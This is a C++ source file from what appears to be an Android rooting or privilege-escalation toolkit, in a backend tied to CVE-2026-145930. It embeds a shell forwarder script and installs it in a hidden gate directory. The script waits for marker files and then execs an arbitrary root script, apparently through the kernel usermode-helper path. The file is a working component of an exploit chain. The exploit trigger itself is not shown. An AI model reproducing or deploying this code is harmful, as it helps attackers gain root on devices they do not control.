#include "session/backend/cve_2026_145930/umh_gate.hpp"

namespace lsprivilege::session::backend::dirtywrap {
    namespace {
        constexpr char kForwarderScript[] =
                "#!/system/bin/sh\n"
                "ROOT_SCRIPT=\"$1\"\n"
                "GATE_DIR=\"$2\"\n"
                "if [ -z \"$ROOT_SCRIPT\" ] || [ -z \"$GATE_DIR\" ]; then\n"
                "    exit 1\n"
                "fi\n"
                "READY=\"$GATE_DIR/ready\"\n"
                "GO=\"$GATE_DIR/go\"\n"
                "CANCEL=\"$GATE_DIR/cancel\"\n"
                "DISPATCHED=\"$GATE_DIR/dispatched\"\n"
                ": > \"$READY\" || exit 2\n"
                "ATTEMPTS=600\n"
                "while [ \"$ATTEMPTS\" -gt 0 ]; do\n"
                "    if [ -e \"$GO\" ]; then\n"
                "        break\n"
                "    fi\n"
                "    sleep 0.05\n"
                "    ATTEMPTS=\"$((ATTEMPTS - 1))\"\n"
                "done\n"
                "if [ ! -e \"$GO\" ]; then\n"
                "    exit 3\n"
                "fi\n"
                "if [ -e \"$CANCEL\" ]; then\n"
                "    exit 0\n"
                "fi\n"
                ": > \"$DISPATCHED\" || exit 4\n"
                "exec /system/bin/sh \"$ROOT_SCRIPT\"\n";

        [[nodiscard]] lsprivilege::platform::MarkerGateSpec make_spec(
                std::string_view runtime_home,
                std::string_view init_mutex_base) noexcept {
            return lsprivilege::platform::MarkerGateSpec{
                    .directory_base = runtime_home,
                    .directory_prefix = ".dirtywrap-gate-",
                    .auxiliary_base = init_mutex_base,
                    .auxiliary_suffix = ".init-once",
                    .entry_filename = "forwarder.sh",
                    .entry_contents = kForwarderScript,
                    .path_capacity = kUmhGatePathFieldCapacity,
            };
        }
    } // namespace

    std::expected<UmhGate, UmhGateError> setup_dirtywrap_umh_gate(
        std::string_view runtime_home, std::string_view init_mutex_base) {
        return lsprivilege::platform::MarkerGate::setup(
                make_spec(runtime_home, init_mutex_base));
    }

    std::expected<UmhGate, UmhGateError> setup_dirtywrap_umh_gate_with_tokens(
        std::string_view runtime_home, std::string_view init_mutex_base,
        std::span<const std::uint64_t> tokens) {
        return lsprivilege::platform::MarkerGate::setup_with_tokens(
                make_spec(runtime_home, init_mutex_base), tokens);
    }
} // namespace lsprivilege::session::backend::dirtywrap
